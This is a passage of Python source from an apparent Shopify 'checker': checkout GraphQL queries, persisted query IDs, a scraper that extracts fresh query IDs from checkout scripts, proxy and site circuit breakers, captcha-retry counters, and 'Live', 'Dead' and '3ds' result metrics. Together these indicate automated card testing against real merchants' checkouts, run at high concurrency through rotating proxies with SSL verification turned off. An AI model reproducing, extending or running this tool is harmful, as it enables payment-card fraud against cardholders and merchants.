paymentMethodIdentifier __typename}... on CustomOnsitePaymentMethod{paymentMethodIdentifier name paymentAttributes __typename}... on ManualPaymentMethod{id name paymentMethodIdentifier __typename}... on DeferredPaymentMethod{orderingIndex displayName __typename}... on CustomerCreditCardPaymentMethod{...CustomerCreditCardPaymentMethodFragment __typename}... on PaypalBillingAgreementPaymentMethod{...PaypalBillingAgreementPaymentMethodFragment __typename}... on NoopPaymentMethod{__typename}__typename}__typename}
"""

QUERY_POLL = """query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{... on ProcessedReceipt{id token redirectUrl confirmationPage{url shouldRedirect __typename}orderStatusPageUrl shopPay shopPayInstallments analytics{checkoutCompletedEventId emitConversionEvent __typename}poNumber orderIdentity{buyerIdentifier id __typename}customerId isFirstOrder eligibleForMarketingOptIn purchaseOrder{...ReceiptPurchaseOrder __typename}orderCreationStatus{__typename}paymentDetails{paymentCardBrand creditCardLastFourDigits paymentAmount{amount currencyCode __typename}paymentGateway financialPendingReason paymentDescriptor buyerActionInfo{... on MultibancoBuyerActionInfo{entity reference __typename}__typename}__typename}shopAppLinksAndResources{mobileUrl qrCodeUrl canTrackOrderUpdates shopInstallmentsViewSchedules shopInstallmentsMobileUrl installmentsHighlightEligible mobileUrlAttributionPayload shopAppEligible shopAppQrCodeKillswitch shopPayOrder buyerHasShopApp buyerHasShopPay orderUpdateOptions __typename}postPurchasePageUrl postPurchasePageRequested postPurchaseVaultedPaymentMethodStatus paymentFlexibilityPaymentTermsTemplate{__typename dueDate dueInDays id translatedName type}__typename}... on ProcessingReceipt{id purchaseOrder{...ReceiptPurchaseOrder __typename}pollDelay __typename}... on WaitingReceipt{id pollDelay __typename}... on ActionRequiredReceipt{id action{... on CompletePaymentChallenge{offsiteRedirect url __typename}... on CompletePaymentChallengeV2{challengeType challengeData __typename}__typename}timeout{millisecondsRemaining __typename}__typename}... on FailedReceipt{id processingError{... on InventoryClaimFailure{__typename}... on InventoryReservationFailure{__typename}... on OrderCreationFailure{paymentsHaveBeenReverted __typename}... on OrderCreationSchedulingFailure{__typename}... on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}... on DiscountUsageLimitExceededFailure{__typename}... on CustomerPersistenceFailure{__typename}__typename}__typename}__typename}fragment ReceiptPurchaseOrder on PurchaseOrder{__typename sessionToken totalAmountToPay{amount currencyCode __typename}checkoutCompletionTarget delivery{... on PurchaseOrderDeliveryTerms{deliveryLines{__typename availableOn deliveryStrategy{handle title description methodType brandedPromise{handle logoUrl lightThemeLogoUrl darkThemeLogoUrl darkThemeCompactLogoUrl lightThemeCompactLogoUrl name __typename}pickupLocation{... on PickupInStoreLocation{name address{address1 address2 city countryCode zoneCode postalCode phone coordinates{latitude longitude __typename}__typename}instructions __typename}... on PickupPointLocation{address{address1 address2 address3 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}__typename}carrierCode carrierName name carrierLogoUrl fromDeliveryOptionGenerator __typename}__typename}deliveryPromisePresentmentTitle{short long __typename}deliveryStrategyBreakdown{__typename amount{... on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}discountRecurringCycleLimit excludeFromDeliveryOptionPrice targetMerchandise{... on PurchaseOrderMerchandiseLine{stableId quantity{... on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{... on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}legacyFee __typename}... on PurchaseOrderBundleLineComponent{stableId quantity merchandise{... on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}... on PurchaseOrderLineComponent{stableId quantity componentCapabilities componentSource merchandise{... on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}__typename}}__typename}lineAmount{amount currencyCode __typename}lineAmountAfterDiscounts{amount currencyCode __typename}destinationAddress{... on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}__typename}groupType targetMerchandise{... on PurchaseOrderMerchandiseLine{stableId quantity{... on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{... on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}legacyFee __typename}... on PurchaseOrderBundleLineComponent{stableId quantity merchandise{... on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}... on PurchaseOrderLineComponent{stableId componentCapabilities componentSource quantity merchandise{... on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}__typename}}__typename}__typename}deliveryExpectations{__typename brandedPromise{name logoUrl handle lightThemeLogoUrl darkThemeLogoUrl __typename}deliveryStrategyHandle deliveryExpectationPresentmentTitle{short long __typename}returnability{returnable __typename}}payment{... on PurchaseOrderPaymentTerms{billingAddress{__typename... on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}... on InvalidBillingAddress{__typename}}paymentLines{amount{amount currencyCode __typename}postPaymentMessage dueAt paymentMethod{... on DirectPaymentMethod{sessionId paymentMethodIdentifier vaultingAgreement creditCard{brand lastDigits __typename}billingAddress{... on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}... on InvalidBillingAddress{__typename}__typename}__typename}... on CustomerCreditCardPaymentMethod{brand displayLastDigits token deletable defaultPaymentMethod requiresCvvConfirmation firstDigits billingAddress{... on StreetAddress{address1 address2 city company countryCode firstName lastName phone postalCode zoneCode __typename}__typename}__typename}... on PurchaseOrderGiftCardPaymentMethod{balance{amount currencyCode __typename}code __typename}... on WalletPaymentMethod{name walletContent{... on ShopPayWalletContent{billingAddress{... on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}... on InvalidBillingAddress{__typename}__typename}sessionToken paymentMethodIdentifier paymentMethod paymentAttributes __typename}... on PaypalWalletContent{billingAddress{... on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}... on InvalidBillingAddress{__typename}__typename}email payerId token expiresAt __typename}... on ApplePayWalletContent{billingAddress{... on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}... on InvalidBillingAddress{__typename}__typename}data signature version __typename}... on GooglePayWalletContent{billingAddress{... on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}... on InvalidBillingAddress{__typename}__typename}signature signedMessage protocolVersion __typename}... on FacebookPayWalletContent{billingAddress{... on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}... on InvalidBillingAddress{__typename}__typename}containerData containerId mode __typename}... on ShopifyInstallmentsWalletContent{autoPayEnabled billingAddress{... on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}... on InvalidBillingAddress{__typename}__typename}disclosureDetails{evidence id type __typename}installmentsToken sessionToken creditCard{brand lastDigits __typename}__typename}__typename}__typename}... on WalletsPlatformPaymentMethod{name walletParams __typename}... on LocalPaymentMethod{paymentMethodIdentifier name displayName billingAddress{... on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}... on InvalidBillingAddress{__typename}__typename}additionalParameters{... on IdealPaymentMethodParameters{bank __typename}__typename}__typename}... on PaymentOnDeliveryMethod{additionalDetails paymentInstructions paymentMethodIdentifier billingAddress{... on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}... on InvalidBillingAddress{__typename}__typename}__typename}... on OffsitePaymentMethod{paymentMethodIdentifier name billingAddress{... on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}... on InvalidBillingAddress{__typename}__typename}__typename}... on ManualPaymentMethod{additionalDetails name paymentInstructions id paymentMethodIdentifier billingAddress{... on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}... on InvalidBillingAddress{__typename}__typename}__typename}... on CustomPaymentMethod{additionalDetails name paymentInstructions id paymentMethodIdentifier billingAddress{... on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}... on InvalidBillingAddress{__typename}__typename}__typename}... on DeferredPaymentMethod{orderingIndex displayName __typename}... on PaypalBillingAgreementPaymentMethod{token billingAddress{... on StreetAddress{address1 address2 city company countryCode firstName lastName phone postalCode zoneCode __typename}__typename}__typename}... on RedeemablePaymentMethod{redemptionSource redemptionContent{... on ShopCashRedemptionContent{redemptionPaymentOptionKind billingAddress{... on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}__typename}redemptionId __typename}... on CustomRedemptionContent{redemptionAttributes{key value __typename}maskedIdentifier paymentMethodIdentifier __typename}... on StoreCreditRedemptionContent{storeCreditAccountId __typename}__typename}__typename}... on CustomOnsitePaymentMethod{paymentMethodIdentifier name __typename}__typename}__typename}__typename}__typename}buyerIdentity{... on PurchaseOrderBuyerIdentityTerms{contactMethod{... on PurchaseOrderEmailContactMethod{email __typename}... on PurchaseOrderSMSContactMethod{phoneNumber __typename}__typename}marketingConsent{... on PurchaseOrderEmailContactMethod{email __typename}... on PurchaseOrderSMSContactMethod{phoneNumber __typename}__typename}__typename}customer{__typename... on GuestProfile{presentmentCurrency countryCode market{id handle __typename}__typename}... on DecodedCustomerProfile{id presentmentCurrency fullName firstName lastName countryCode email imageUrl acceptsSmsMarketing acceptsEmailMarketing ordersCount phone __typename}... on BusinessCustomerProfile{checkoutExperienceConfiguration{editableShippingAddress __typename}id presentmentCurrency fullName firstName lastName acceptsSmsMarketing acceptsEmailMarketing countryCode imageUrl email ordersCount phone market{id handle __typename}__typename}}purchasingCompany{company{id externalId name __typename}contact{locationCount __typename}location{id externalId name __typename}__typename}__typename}merchandise{taxesIncluded merchandiseLines{stableId legacyFee merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}lineComponents{...PurchaseOrderBundleLineComponent __typename}components{...PurchaseOrderLineComponent __typename}quantity{__typename... on PurchaseOrderMerchandiseQuantityByItem{items __typename}}recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}lineAmount{__typename amount currencyCode}__typename}__typename}tax{totalTaxAmountV2{__typename amount currencyCode}totalDutyAmount{amount currencyCode __typename}totalTaxAndDutyAmount{amount currencyCode __typename}totalAmountIncludedInTarget{amount currencyCode __typename}__typename}discounts{lines{...PurchaseOrderDiscountLineFragment __typename}__typename}legacyRepresentProductsAsFees totalSavings{amount currencyCode __typename}subtotalBeforeTaxesAndShipping{amount currencyCode __typename}legacySubtotalBeforeTaxesShippingAndFees{amount currencyCode __typename}legacyAggregatedMerchandiseTermsAsFees{title description total{... on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}landedCostDetails{incotermInformation{incoterm reason __typename}__typename}optionalDuties{buyerRefusesDuties refuseDutiesPermitted __typename}dutiesIncluded tip{tipLines{amount{amount currencyCode __typename}__typename}__typename}hasOnlyDeferredShipping note{customAttributes{key value __typename}message __typename}shopPayArtifact{optIn{vaultPhone __typename}__typename}recurringTotals{fixedPrice{amount currencyCode __typename}fixedPriceCount interval intervalCount recurringPrice{amount currencyCode __typename}title __typename}checkoutTotalBeforeTaxesAndShipping{__typename amount currencyCode}checkoutTotal{__typename amount currencyCode}checkoutTotalTaxes{__typename amount currencyCode}subtotalBeforeReductions{__typename amount currencyCode}deferredTotal{amount{__typename... on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}dueAt subtotalAmount{__typename... on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}taxes{__typename... on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}__typename}metafields{key namespace value valueType:type __typename}}fragment ProductVariantSnapshotMerchandiseDetails on ProductVariantSnapshot{variantId options{name value __typename}productTitle title productUrl untranslatedTitle untranslatedSubtitle sellingPlan{name id digest deliveriesPerBillingCycle prepaid subscriptionDetails{billingInterval billingIntervalCount billingMaxCycles deliveryInterval deliveryIntervalCount __typename}__typename}deferredAmount{amount currencyCode __typename}digest giftCard image{altText one:url(transform:{maxWidth:64,maxHeight:64})two:url(transform:{maxWidth:128,maxHeight:128})four:url(transform:{maxWidth:256,maxHeight:256})__typename}price{amount currencyCode __typename}productId productType properties{...MerchandiseProperties __typename}requiresShipping sku taxCode taxable vendor weight{unit value __typename}__typename}fragment MerchandiseProperties on MerchandiseProperty{name value{... on MerchandisePropertyValueString{string:value __typename}... on MerchandisePropertyValueInt{int:value __typename}... on MerchandisePropertyValueFloat{float:value __typename}... on MerchandisePropertyValueBoolean{boolean:value __typename}... on MerchandisePropertyValueJson{json:value __typename}__typename}visible __typename}fragment DiscountDetailsFragment on Discount{... on CustomDiscount{title description presentationLevel allocationMethod targetSelection targetType signature signatureUuid type value{... on PercentageValue{percentage __typename}... on FixedAmountValue{appliesOnEachItem fixedAmount{... on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}... on CodeDiscount{title code presentationLevel allocationMethod message targetSelection targetType value{... on PercentageValue{percentage __typename}... on FixedAmountValue{appliesOnEachItem fixedAmount{... on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}... on DiscountCodeTrigger{code __typename}... on AutomaticDiscount{presentationLevel title allocationMethod message targetSelection targetType value{... on PercentageValue{percentage __typename}... on FixedAmountValue{appliesOnEachItem fixedAmount{... on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}__typename}__typename}__typename}fragment PurchaseOrderBundleLineComponent on PurchaseOrderBundleLineComponent{stableId merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}quantity recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}totalAmount{__typename amount currencyCode}__typename}fragment PurchaseOrderLineComponent on PurchaseOrderLineComponent{stableId componentCapabilities componentSource merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}quantity recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}totalAmount{__typename amount currencyCode}__typename}fragment PurchaseOrderDiscountLineFragment on PurchaseOrderDiscountLine{discount{...DiscountDetailsFragment __typename}lineAmount{amount currencyCode __typename}deliveryAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}merchandiseAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}__typename}
"""

# ============================================================
# Persisted IDs
# ============================================================
PERSISTED_IDS = {
    "Proposal":            "309818bc347609fe16fc20fe9ceeea7a131dc0bdf882e7548834fa9d25cf7b8a",
    "SubmitForCompletion": "4ffaae6692ca0c625454c15d8a9793226c6189cf8e1c9891fad3edc36f678250",
    "PollForReceipt":      "b6c50b595c99059d846ceee679b75e8c5b313448841a30b27acda578819edb2c",
}
USE_PERSISTED_ENDPOINT = True


# ============================================================
# QID Scraper — ديناميكية معرفات Persisted Queries
# ============================================================
_QIDS_CACHE: Dict[str, tuple] = {}
_QIDS_CACHE_LOCK = asyncio.Lock()
_QIDS_TTL = 3600.0

# A6: in-flight dedup
_QIDS_INFLIGHT: Dict[str, asyncio.Event] = {}

# A7: circuit breaker
_QIDS_SCRAPE_FAILS: Dict[str, int] = {}
_QIDS_SCRAPE_DEAD: Dict[str, float] = {}
_QIDS_SCRAPE_LOCK = asyncio.Lock()
_QIDS_SCRAPE_MAX_FAILS = 3
_QIDS_SCRAPE_COOLDOWN = 300.0

_QID_CTX: contextvars.ContextVar = contextvars.ContextVar(
    "shopify_qids", default=None
)

_CAPTCHA_RETRY_CTX: contextvars.ContextVar = contextvars.ContextVar(
    "shopify_captcha_retries", default=0
)


_QID_PATTERNS = (
    r'\{{id:"([a-f0-9]{{64}})",type:"\w+",name:"{op}"',
    r'\{{id:"([a-f0-9]{{64}})",name:"{op}"',
    r'name:"{op}"[^}}]{{0,2000}}?id:"([a-f0-9]{{64}})"',
    r'id:"([a-f0-9]{{64}})"[^}}]{{0,2000}}?name:"{op}"',
    r'"{op}"\s*:\s*"([a-f0-9]{{64}})"',
)

_QID_OPS = ("Proposal", "SubmitForCompletion",
            "PollForReceipt", "ActivatedExtensionMetafields")

_REQUIRED_QID_OPS = ("Proposal", "SubmitForCompletion", "PollForReceipt")


def _qids_complete(qids) -> bool:
    """True إذا كانت كل الـQIDs المطلوبة موجودة (تجنّب الخلط بين builds)."""
    if not isinstance(qids, dict) or not qids:
        return False
    return all(bool(qids.get(op)) for op in _REQUIRED_QID_OPS)


def _find_js_urls(html_text: str, base_url: str) -> List[str]:
    urls = set()
    try:
        p = urlparse(base_url)
        origin = f"{p.scheme}://{p.netloc}"
        for m in re.finditer(
            r'(?:src|href)=["\']([^"\']+\.js[^"\']*)["\']',
            html_text or "",
        ):
            u = m.group(1)
            if u.startswith("//"):
                u = "https:" + u
            elif u.startswith("/"):
                u = origin + u
            elif not u.startswith("http"):
                u = origin + "/" + u.lstrip("/")
            urls.add(u)
    except Exception:
        pass
    return sorted(urls)


async def _scrape_qids_from_js(session, js_url: str, referer: str, proxy):
    try:
        kw = {"headers": {"accept": "*/*", "referer": referer}, "timeout": 3}
        if proxy:
            kw["proxy"] = proxy
        r = await session.get(js_url, **kw)
        if r.status_code != 200:
            return {}
        js = r.text or ""
        if len(js) < 500 or len(js) > 2_000_000:
            return {}
        hits = {}
        for op in _QID_OPS:
            for pat in _QID_PATTERNS:
                try:
                    m = re.search(pat.format(op=op), js)
                except re.error:
                    m = None
                if m:
                    hits[op] = m.group(1)
                    break
        return hits
    except Exception:
        return {}


async def scrape_qids(session, checkout_html: str, checkout_url: str,
                      proxy=None, deadline: float = 12.0) -> Dict[str, str]:
    js_urls = _find_js_urls(checkout_html, checkout_url)[:30]
    if not js_urls:
        return {}
    tasks = [
        _scrape_qids_from_js(session, u, checkout_url, proxy)
        for u in js_urls
    ]
    try:
        done = await asyncio.wait_for(
            asyncio.gather(*tasks, return_exceptions=True),
            timeout=deadline,
        )
    except asyncio.TimeoutError:
        return {}
    result: Dict[str, str] = {}
    for h in done:
        if isinstance(h, dict):
            for k, v in h.items():
                if v and k not in result:
                    result[k] = v
    return result


async def _get_or_scrape_qids(build_id, session, html, url, proxy):
    dom = ""
    try:
        dom = (urlparse(url).netloc or "").lower().strip()
    except Exception:
        dom = ""
    cache_key = f"{dom}:{build_id}" if (dom and build_id) else (dom or str(build_id or url or "default"))
    now = time.time()

    # A7: circuit breaker — skip dead keys temporarily
    async with _QIDS_SCRAPE_LOCK:
        _dead_until = _QIDS_SCRAPE_DEAD.get(cache_key, 0.0)
        if _dead_until > now:
            return None

    # 1. Cache check (exact build+domain key, then domain-level cache)
    _cached = None
    async with _QIDS_CACHE_LOCK:
        entry = _QIDS_CACHE.get(cache_key)
        if entry and now - entry[1] < _QIDS_TTL and _qids_complete(entry[0]):
            _cached = dict(entry[0])
        elif dom and dom in _QIDS_CACHE:
            d_entry = _QIDS_CACHE.get(dom)
            if d_entry and now - d_entry[1] < _QIDS_TTL and _qids_complete(d_entry[0]):
                _cached = dict(d_entry[0])
    if _cached is not None:
        try:
            async with _METRICS_LOCK:
                _METRICS["QID_CACHE_HITS"] += 1
        except Exception:
            pass
        return _cached

    # 2. Claim ownership or join in-flight
    owner = False
    ev = None
    async with _QIDS_CACHE_LOCK:
        ev = _QIDS_INFLIGHT.get(cache_key)
        if ev is None:
            ev = asyncio.Event()
            _QIDS_INFLIGHT[cache_key] = ev
            owner = True

    # 3. Waiter path
    if not owner:
        try:
            await asyncio.wait_for(ev.wait(), timeout=18)
        except asyncio.TimeoutError:
            pass
        async with _QIDS_CACHE_LOCK:
            entry = _QIDS_CACHE.get(cache_key) or (_QIDS_CACHE.get(dom) if dom else None)
            return dict(entry[0]) if entry else None

    # 4. Owner path
    try:
        try:
            async with _METRICS_LOCK:
                _METRICS["QID_CACHE_MISSES"] += 1
        except Exception:
            pass
        discovered = await scrape_qids(session, html, url, proxy)
        if discovered and _qids_complete(discovered):
            ts_now = time.time()
            async with _QIDS_CACHE_LOCK:
                _QIDS_CACHE[cache_key] = (dict(discovered), ts_now)
                if dom:
                    _QIDS_CACHE[dom] = (dict(discovered), ts_now)
        return discovered or None
    finally:
        try:
            ev.set()
        except Exception:
            pass
        _cache_ok = False
        try:
            async with _QIDS_CACHE_LOCK:
                _QIDS_INFLIGHT.pop(cache_key, None)
                _cached_entry = _QIDS_CACHE.get(cache_key) or (_QIDS_CACHE.get(dom) if dom else None)
                _cache_ok = _cached_entry is not None and _qids_complete(_cached_entry[0])
        except Exception:
            pass
        # A7: circuit breaker tracking + A8: metrics
        try:
            async with _QIDS_SCRAPE_LOCK:
                if _cache_ok:
                    _QIDS_SCRAPE_FAILS.pop(cache_key, None)
                    _QIDS_SCRAPE_DEAD.pop(cache_key, None)
                else:
                    _QIDS_SCRAPE_FAILS[cache_key] = _QIDS_SCRAPE_FAILS.get(cache_key, 0) + 1
                    if _QIDS_SCRAPE_FAILS[cache_key] >= _QIDS_SCRAPE_MAX_FAILS:
                        _QIDS_SCRAPE_DEAD[cache_key] = time.time() + _QIDS_SCRAPE_COOLDOWN
                        _QIDS_SCRAPE_FAILS[cache_key] = 0
            async with _METRICS_LOCK:
                if _cache_ok:
                    _METRICS["QID_SCRAPE_SUCCESS"] += 1
                else:
                    _METRICS["QID_SCRAPE_FAIL"] += 1
        except Exception:
            pass


def _safe_float(val, default: float = 0.0) -> float:
    if val is None or isinstance(val, bool):
        return default
    try:
        s = str(val).replace(",", "").strip()
        if not s:
            return default
        return float(s)
    except (TypeError, ValueError):
        return default


def _json_dumps(obj) -> bytes:
    return json.dumps(obj, separators=(",", ":")).encode()



def _safe_get(obj, *keys, default=None):
    cur = obj
    for k in keys:
        if cur is None:
            return default
        if isinstance(k, int):
            if isinstance(cur, (list, tuple)) and -len(cur) <= k < len(cur):
                cur = cur[k]
            else:
                return default
        else:
            if isinstance(cur, dict):
                cur = cur.get(k)
            else:
                return default
    return cur if cur is not None else default


def _json_loads(data):
    if isinstance(data, bytes):
        data = data.decode("utf-8", errors="ignore")
    return json.loads(data)


# ============================================================
# File-Level Config (No .env file required)
# ============================================================
_CFG = {
    "LOG_LEVEL": "INFO",
    "PORT": 5000,
    "DATA_DIR": "",
    "MAX_CONCURRENT": 150,
    "MAX_PER_SITE_INITIAL": 6,
    "MAX_PER_SITE_MIN": 2,
    "MAX_PER_SITE_MAX": 18,
    "MAX_PER_USER": 100,
    "CB_PROXY_FAIL_THRESHOLD": 5,
    "CB_PROXY_COOLDOWN_SEC": 300,
    "CB_SITE_FAIL_THRESHOLD": 3,
    "CB_SITE_COOLDOWN_SEC": 60,
    "CB_MAX_TRACKED": 500,
    "ADAPTIVE_SUCCESS_STREAK": 10,
    "ADAPTIVE_FAIL_STREAK": 5,
    "METRICS_WINDOW": 2000,
    "PRODUCTS_CACHE_TTL": 120,
    "PRODUCTS_CACHE_MAX": 500,
    "PRODUCTS_CACHE_KEEP_RATIO": 0.8,
    "PRODUCTS_CACHE_STALE_MULT": 5.0,
    "CLEANUP_INTERVAL_SEC": 120,
    "MIN_PRICE": 0.5,
    "MAX_PRICE": 100.0,
    "POLL_ATTEMPTS": 15,
    "POLL_MAX_DELAY": 4.0,
    "VERIFY_SSL": False,
    "CAPTCHA_RETRY_MAX": 1,
    "STEP_PACING_MIN_SEC": 0.0,
    "STEP_PACING_MAX_SEC": 0.0,
}


def _cfg(key, default=None):
    return _CFG.get(key, default)


# ============================================================
# Logging
# ============================================================
logger = logging.getLogger("shopify_checker")
if not logger.handlers:
    logging.basicConfig(
        level=getattr(logging, str(_CFG.get("LOG_LEVEL", "INFO")).upper(), logging.INFO),
        format="%(asctime)s - %(levelname)s - %(message)s",
    )


# ============================================================
# Config
# ============================================================



# ============================================================
# Metrics (A8: expanded)
# ============================================================
_METRICS = Counter({
    "Live": 0, "Dead": 0, "3ds": 0, "SITE_ERROR": 0,
    "PROXY_ERROR": 0, "AMBIGUOUS": 0, "CAPTCHA": 0,
    "TIMEOUT": 0, "ORDER_PROCESSING": 0, "total_requests": 0,
    "PENDING_TERMS_RECOVERED": 0,
    "QID_CACHE_HITS": 0,
    "QID_CACHE_MISSES": 0,
    "QID_SCRAPE_SUCCESS": 0,
    "QID_SCRAPE_FAIL": 0,
    "PCI_FALLBACK_USED": 0,
    "CAPTCHA_PROXY_ROTATIONS": 0,
    "HTTP_429_COUNT": 0,
})
_METRICS_LOCK = asyncio.Lock()
_LATENCIES = deque(maxlen=_cfg("METRICS_WINDOW", 2000))
_ACTIVE_WORKERS = 0


# ============================================================
# Proxy Circuit Breaker
# ============================================================
class ProxyCircuitBreaker:
    def __init__(self):
        self._fails = {}
        self._dead_until = {}
        self._lock = asyncio.Lock()
        self._threshold = _cfg("CB_PROXY_FAIL_THRESHOLD", 5)
        self._cooldown = _cfg("CB_PROXY_COOLDOWN_SEC", 300)
        self._max_tracked = _cfg("CB_MAX_TRACKED", 500)

    async def record_success(self, proxy):
        if not proxy:
            return
        async with self._lock:
            self._fails.pop(proxy, None)
            self._dead_until.pop(proxy, None)

    async def record_fail(self, proxy):
        if not proxy:
            return
        async with self._lock:
            self._fails[proxy] = self._fails.get(proxy, 0) + 1
            if self._fails[proxy] >= self._threshold:
                self._dead_until[proxy] = time.time() + self._cooldown
                self._fails[proxy] = 0
            if len(self._fails) > self._max_tracked:
                sorted_fails = sorted(self._fails.items(), key=lambda x: x[1])
                to_remove = len(self._fails) - int(self._max_tracked * 0.8)
                for k, _ in sorted_fails[:to_remove]:
                    self._fails.pop(k, None)

    async def is_healthy(self, proxy):
        if not proxy:
            return False
        async with self._lock:
            until = self._dead_until.get(proxy, 0)
            if until > time.time():
                return False
            self._dead_until.pop(proxy, None)
            return True


# ============================================================
# Site Circuit Breaker
# ============================================================
class SiteCircuitBreaker:
    def __init__(self):
        self._fails = {}
        self._dead_until = {}
        self._lock = asyncio.Lock()
        self._threshold = _cfg("CB_SITE_FAIL_THRESHOLD", 3)
        self._cooldown = _cfg("CB_SITE_COOLDOWN_SEC", 60)
        self._max_tracked = _cfg("CB_MAX_TRACKED", 500)

    async def record_success(self, domain):
        if not domain:
            return
        async with self._lock:
            self._fails.pop(domain, None)
            self._dead_until.pop(domain, None)

    async def record_fail(self, domain):
        if not domain:
            return
        async with self._lock:
            self._fails[domain] = self._fails.get(domain, 0) + 1
            if self._fails[domain] >= self._threshold:
                self._dead_until[domain] = time.time() + self._cooldown
                self._fails[domain] = 0
            if len(self._fails) > self._max_tracked:
                sorted_fails = sorted(self._fails.items(), key=lambda x: x[1])
                to_remove = len(self._fails) - int(self._max_tracked * 0.8)
                for k, _ in sorted_fails[:to_remove]:
                    self._fails.pop(k, None)

    async def is_healthy(self, domain):
        if not domain:
            return False
        async with self._lock:
            until = self._dead_until.get(domain, 0)
            if until > time.time():
                return False
            self._dead_until.pop(domain, None)
            return True


# ============================================================
# Adaptive Semaphore
# ============================================================
class AdaptiveSemaphore:
    def __init__(self, initial, min_v, max_v, success_thresh, fail_thresh):
        self.limit = initial
        self.min = min_v
        self.max = max_v
        self._succ_t = success_thresh
        self._fail_t = fail_thresh
        self._cur = 0
        self._cond = asyncio.Condition()
        self._succ_streak = 0
        self._fail_streak = 0

    async def __aenter__(self):
        async with self._cond:
            while self._cur >= self.limit:
                await self._cond.wait()
            self._cur += 1
        return self

    async def __aexit__(self, *exc):
        async with self._cond:
            self._cur -= 1
            self._cond.notify()

    async def on_success(self):
        async with self._cond:
            self._succ_streak += 1
            self._fail_streak = 0
            if self._succ_streak >= self._succ_t and self.limit < self.max:
                self.limit = min(self.limit + 2, self.max)
                self._succ_streak = 0
                self._cond.notify_all()

    async def on_fail(self):
        async with self._cond:
            self._fail_streak += 1
            self._succ_streak = 0
            if self._fail_streak >= self._fail_t and self.limit > self.min:
                self.limit = max(self.limit // 2, self.min)
